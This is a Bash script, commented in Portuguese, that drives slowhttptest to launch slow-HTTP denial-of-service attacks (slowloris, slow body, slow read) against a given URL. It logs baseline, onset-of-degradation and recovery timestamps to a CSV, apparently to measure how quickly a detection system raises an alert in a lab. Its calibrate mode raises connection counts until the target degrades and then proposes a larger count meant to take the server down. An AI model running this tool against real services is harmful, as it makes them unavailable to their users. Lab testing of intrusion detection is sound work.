#!/usr/bin/env bash
# slowdos.sh — DoS slow-HTTP (slowloris / slow body / slow read) com ground truth em UTC (ms)
# Uso: ./slowdos.sh [run|calibrate] -t URL [opções]   |   ./slowdos.sh -h
set -euo pipefail

# ---------- padrões (sobreponíveis por flag ou ambiente) ----------
TARGET="${TARGET:-}"
MODE="H"
CONNS="${CONNS:-120}"
RATE="${RATE:-20}"
INTERVAL="${INTERVAL:-10}"
DURATION="${DURATION:-120}"
GRACE="${GRACE:-20}"
PROBE="${PROBE:-2}"
SAMPLE_INTERVAL="${SAMPLE_INTERVAL:-1}"
PROBE_TIMEOUT="${PROBE_TIMEOUT:-5}"
LAT_THRESHOLD="${LAT_THRESHOLD:-5.0}"
BASELINE_SECS="${BASELINE_SECS:-20}"
RECOVERY_TIMEOUT="${RECOVERY_TIMEOUT:-90}"
FD_MIN="${FD_MIN:-2048}"
PORT_ARG=""
OUTDIR_ARG=""
CMD="run"
ATTACK_PID=""
ONSET_MS=""
RECOVERED=0

usage() {
  cat <<'U'
uso: slowdos.sh [run|calibrate] -t URL [opções]

  -t, --target URL    alvo, ex. http://192.168.20.13/  (obrigatório)
  -P, --port N        porta do alvo (sobrepõe a porta da URL)
  -m, --mode H|B|X    H=slowloris (padrão) | B=slow body | X=slow read
  -c, --conns N       conexões (padrão 120)
  -r, --rate N        conexões por segundo (padrão 20)
  -i, --interval N    intervalo de follow-up em s (padrão 10)
  -l, --duration N    duração máxima em s (padrão 120)
  -g, --grace N       segundos de ataque após o onset (padrão 20)
      --probe N       intervalo de sonda em s (padrão 2)
  -o, --outdir DIR    diretório de saída
  -h, --help          esta ajuda

Precedência: flag > variável de ambiente > padrão.
U
}

need_num() {
  case "$2" in ''|*[!0-9]*) echo "$1 inválido: '$2'" >&2; exit 1 ;; esac
}

# ---------- parsing ----------
while [ $# -gt 0 ]; do
  case "$1" in
    run|calibrate) CMD="$1"; shift ;;
    -t|--target)   TARGET="${2:?falta a URL}"; shift 2 ;;
    -P|--port)     PORT_ARG="${2:?falta a porta}"; shift 2 ;;
    -m|--mode)     MODE="${2:?falta o modo}"; shift 2 ;;
    -c|--conns)    CONNS="${2:?falta N}"; shift 2 ;;
    -r|--rate)     RATE="${2:?falta N}"; shift 2 ;;
    -i|--interval) INTERVAL="${2:?falta N}"; shift 2 ;;
    -l|--duration) DURATION="${2:?falta N}"; shift 2 ;;
    -g|--grace)    GRACE="${2:?falta N}"; shift 2 ;;
    --probe)       PROBE="${2:?falta N}"; shift 2 ;;
    -o|--outdir)   OUTDIR_ARG="${2:?falta DIR}"; shift 2 ;;
    -h|--help)     usage; exit 0 ;;
    *) echo "opção desconhecida: $1" >&2; usage; exit 1 ;;
  esac
done

# ---------- validação ----------
case "$MODE" in
  H) MODE_FLAG="-H" ;;
  B) MODE_FLAG="-B" ;;
  X) MODE_FLAG="-X" ;;
  *) echo "modo inválido: $MODE (use H, B ou X)" >&2; exit 1 ;;
esac

[ -n "$TARGET" ] || { echo "falta o alvo: use -t URL" >&2; usage; exit 1; }
case "$TARGET" in
  http://*|https://*) ;;
  *) echo "a URL tem de começar por http:// ou https://" >&2; exit 1 ;;
esac

need_num "-c" "$CONNS"
need_num "-r" "$RATE"
need_num "-i" "$INTERVAL"
need_num "-l" "$DURATION"
need_num "-g" "$GRACE"
need_num "--probe" "$PROBE"

if [ -n "$PORT_ARG" ]; then
  need_num "-P" "$PORT_ARG"
  [ "$PORT_ARG" -ge 1 ] && [ "$PORT_ARG" -le 65535 ] || { echo "porta fora de 1-65535" >&2; exit 1; }
  _scheme=$(printf '%s' "$TARGET" | sed -nE 's#^(https?)://.*#\1#p')
  _rest=$(printf '%s' "$TARGET" | sed -E 's#^https?://##')
  _host=$(printf '%s' "$_rest" | sed -E 's#^([^/:]*).*#\1#')
  _path=$(printf '%s' "$_rest" | sed -E 's#^[^/]*##')
  TARGET="${_scheme}://${_host}:${PORT_ARG}${_path}"
  PORT="$PORT_ARG"
fi

STAMP="$(date -u +%Y%m%dT%H%M%SZ)"
OUTDIR="${OUTDIR_ARG:-./run_$STAMP}"
CSV="$OUTDIR/groundtruth.csv"
RAW="$OUTDIR/slowhttptest.log"
STATS="$OUTDIR/stats"

HOST=$(printf '%s' "$TARGET" | sed -E 's#^https?://##; s#/.*$##; s#:.*$##')
if [ -z "${PORT:-}" ]; then
  PORT=$(printf '%s' "$TARGET" | sed -nE 's#^https?://[^:/]+:([0-9]+).*#\1#p')
  [ -n "${PORT:-}" ] || { case "$TARGET" in https://*) PORT=443 ;; *) PORT=80 ;; esac; }
fi

cleanup() {
  if [ -n "$ATTACK_PID" ] && kill -0 "$ATTACK_PID" 2>/dev/null; then
    kill -TERM "$ATTACK_PID" 2>/dev/null || true
    wait "$ATTACK_PID" 2>/dev/null || true
  fi
}
trap cleanup EXIT INT TERM

log_ev() {
  printf '%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s\n' \
    "$1" "$2" "$(date -u +%s%3N)" "$(date -u +%Y-%m-%dT%H:%M:%S.%3NZ)" \
    "$(awk '{printf "%.3f", $1}' /proc/uptime)" \
    "$TARGET" "$SRC_IP" "$CONNS" "$RATE" "$MODE_FLAG" \
    "${3:-}" "${4:-}" "${5:-}" "${6:-}" >> "$CSV"
}

probe() {
  local out
  out=$(curl -sS -o /dev/null -m "$PROBE_TIMEOUT" -w '%{http_code} %{time_total}' "$TARGET" 2>/dev/null) \
    || out="000 ${PROBE_TIMEOUT}"
  printf '%s' "$out"
}

established() {
  ss -Htan state established "( sport = :$PORT )" 2>/dev/null | wc -l | tr -d ' '
}

preflight() {
  local missing=0
  for t in slowhttptest curl ss awk sha256sum; do
    command -v "$t" >/dev/null || { echo "falta: $t" >&2; missing=1; }
  done
  [ "$missing" -eq 0 ] || exit 1

  local hard; hard=$(ulimit -Hn)
  if [ "$hard" != "unlimited" ] && [ "$hard" -lt $((CONNS + 200)) ]; then
    echo "hard limit -n=$hard insuficiente para -c $CONNS; ajustar /etc/security/limits.conf" >&2
    exit 1
  fi
  ulimit -n "$FD_MIN" 2>/dev/null || true

  SRC_IP=$(ip -4 route get "$HOST" 2>/dev/null \
    | awk '{for(i=1;i<=NF;i++) if($i=="src"){print $(i+1); exit}}')
  [ -n "${SRC_IP:-}" ] || SRC_IP="desconhecido"

  local r; r=$(probe)
  case "$r" in 000*) echo "alvo inacessivel em $TARGET ($r)" >&2; exit 1 ;; esac

  echo "preflight ok | alvo $TARGET porta $PORT | origem $SRC_IP | rtt ${r#* }s"
  echo "modo $MODE_FLAG | c $CONNS | r $RATE | i $INTERVAL | l $DURATION | grace $GRACE | probe $PROBE"
}

init_csv() {
  mkdir -p "$OUTDIR"
  printf '%s\n' "event,phase,epoch_ms_utc,iso8601_utc,mono_offset_s,target,source_ip,connections,rate_per_s,mode,http_code,time_total_s,established_local,note" > "$CSV"
}

write_manifest() {
  {
    echo "# Run $STAMP"
    echo
    echo "- alvo: $TARGET (porta $PORT)"
    echo "- origem: $SRC_IP"
    echo "- modo $MODE_FLAG | c $CONNS | r $RATE | i $INTERVAL | l $DURATION | grace $GRACE | probe $PROBE"
    echo "- amostragem ${SAMPLE_INTERVAL}s | limiar de latencia ${LAT_THRESHOLD}s"
    echo
    echo "## Offset de clock (atacante)"
    if command -v chronyc >/dev/null; then
      chronyc tracking 2>/dev/null | sed 's/^/    /'
    elif command -v ntpdate >/dev/null; then
      ntpdate -q "$HOST" 2>&1 | sed 's/^/    /'
    else
      timedatectl 2>/dev/null | sed 's/^/    /' || echo "    sem ferramenta de clock"
    fi
    echo
    echo "## Colunas do groundtruth.csv"
    echo 'event: baseline_start, baseline_end, attack_start, sample, onset, attack_end, recovery_ok, recovery_timeout'
    echo 'onset = primeiro instante de degradacao (HTTP != 2xx/3xx ou latencia >= limiar).'
    echo 'MTTA = epoch_ms_utc(alerta) - epoch_ms_utc(onset).'
    echo
    echo "## Integridade"
    sha256sum "$CSV" "$RAW" 2>/dev/null || true
  } > "$OUTDIR/README.md"
}

baseline() {
  log_ev baseline_start baseline "" "" "$(established)"
  local end=$(( $(date -u +%s) + BASELINE_SECS ))
  while [ "$(date -u +%s)" -lt "$end" ]; do
    local r; r=$(probe)
    log_ev sample baseline "${r%% *}" "${r##* }" "$(established)"
    sleep "$SAMPLE_INTERVAL"
  done
  log_ev baseline_end baseline "" "" "$(established)"
}

sampler() {
  while :; do
    local r code lat est now
    r=$(probe); code=${r%% *}; lat=${r##* }; est=$(established)
    log_ev sample attack "$code" "$lat" "$est"

    if [ -z "$ONSET_MS" ]; then
      local hit=0
      case "$code" in 2??|3??) ;; *) hit=1 ;; esac
      awk -v a="$lat" -v b="$LAT_THRESHOLD" 'BEGIN{exit !(a+0>=b+0)}' && hit=1
      if [ "$hit" -eq 1 ]; then
        ONSET_MS=$(date -u +%s%3N)
        log_ev onset attack "$code" "$lat" "$est" "primeira degradacao observada"
      fi
    fi

    now=$(date -u +%s%3N)
    [ -n "$ONSET_MS" ] && [ $(( now - ONSET_MS )) -ge $(( GRACE * 1000 )) ] && return 0
    [ $(( now - ATTACK_T0 )) -ge $(( DURATION * 1000 )) ] && return 0
    sleep "$SAMPLE_INTERVAL"
  done
}

recovery() {
  local ok=0 end=$(( $(date -u +%s) + RECOVERY_TIMEOUT ))
  while [ "$(date -u +%s)" -lt "$end" ]; do
    local r; r=$(probe)
    log_ev sample recovery "${r%% *}" "${r##* }" "$(established)"
    case "${r%% *}" in 2??) ok=$((ok + 1)) ;; *) ok=0 ;; esac
    if [ "$ok" -ge 3 ]; then
      log_ev recovery_ok recovery "" "" "$(established)"
      RECOVERED=1
      return 0
    fi
    sleep "$SAMPLE_INTERVAL"
  done
  log_ev recovery_timeout recovery "" "" "$(established)"
}

run_attack() {
  init_csv
  preflight
  write_manifest
  echo "saida: $OUTDIR"

  baseline

  ATTACK_T0=$(date -u +%s%3N)
  log_ev attack_start attack "" "" "$(established)"
  slowhttptest "$MODE_FLAG" -c "$CONNS" -r "$RATE" -i "$INTERVAL" -l "$DURATION" \
    -p "$PROBE" -t GET -u "$TARGET" -x 24 -v 2 -g -o "$STATS" > "$RAW" 2>&1 &
  ATTACK_PID=$!

  sampler || true
  log_ev attack_end attack "" "" "$(established)"
  kill -TERM "$ATTACK_PID" 2>/dev/null || true
  wait "$ATTACK_PID" 2>/dev/null || true
  ATTACK_PID=""

  recovery
  write_manifest

  echo "onset ${ONSET_MS:-nenhum} | recuperado $RECOVERED | csv $CSV"
  [ "$RECOVERED" -eq 1 ] || echo "AVISO: alvo nao recuperou em ${RECOVERY_TIMEOUT}s" >&2
}

calibrate() {
  echo "calibrando $TARGET (porta $PORT) — procura do joelho de degradacao"
  local c
  for c in 40 60 90 120 180 240 360; do
    CONNS="$c"
    echo "--- c=$c"
    slowhttptest -H -c "$c" -r 20 -i 10 -l 25 -p 1 -t GET -u "$TARGET" -x 24 >/dev/null 2>&1 &
    local pid=$! bad=0
    local i
    for i in $(seq 1 20); do
      sleep 1
      local r; r=$(probe)
      case "${r%% *}" in 2??|3??) ;; *) bad=1; break ;; esac
    done
    kill -TERM "$pid" 2>/dev/null || true
    wait "$pid" 2>/dev/null || true
    if [ "$bad" -eq 1 ]; then
      echo "=> joelho em -c $c"
      echo "   perfil de degradacao: -c $c"
      echo "   perfil de queda:      -c $(( c * 3 ))"
      return 0
    fi
    sleep 5
  done
  echo "=> sem degradacao ate -c 360; suspeitar de proxy reverso ou servidor event-driven"
}

case "$CMD" in
  run)       run_attack ;;
  calibrate) preflight; calibrate ;;
esac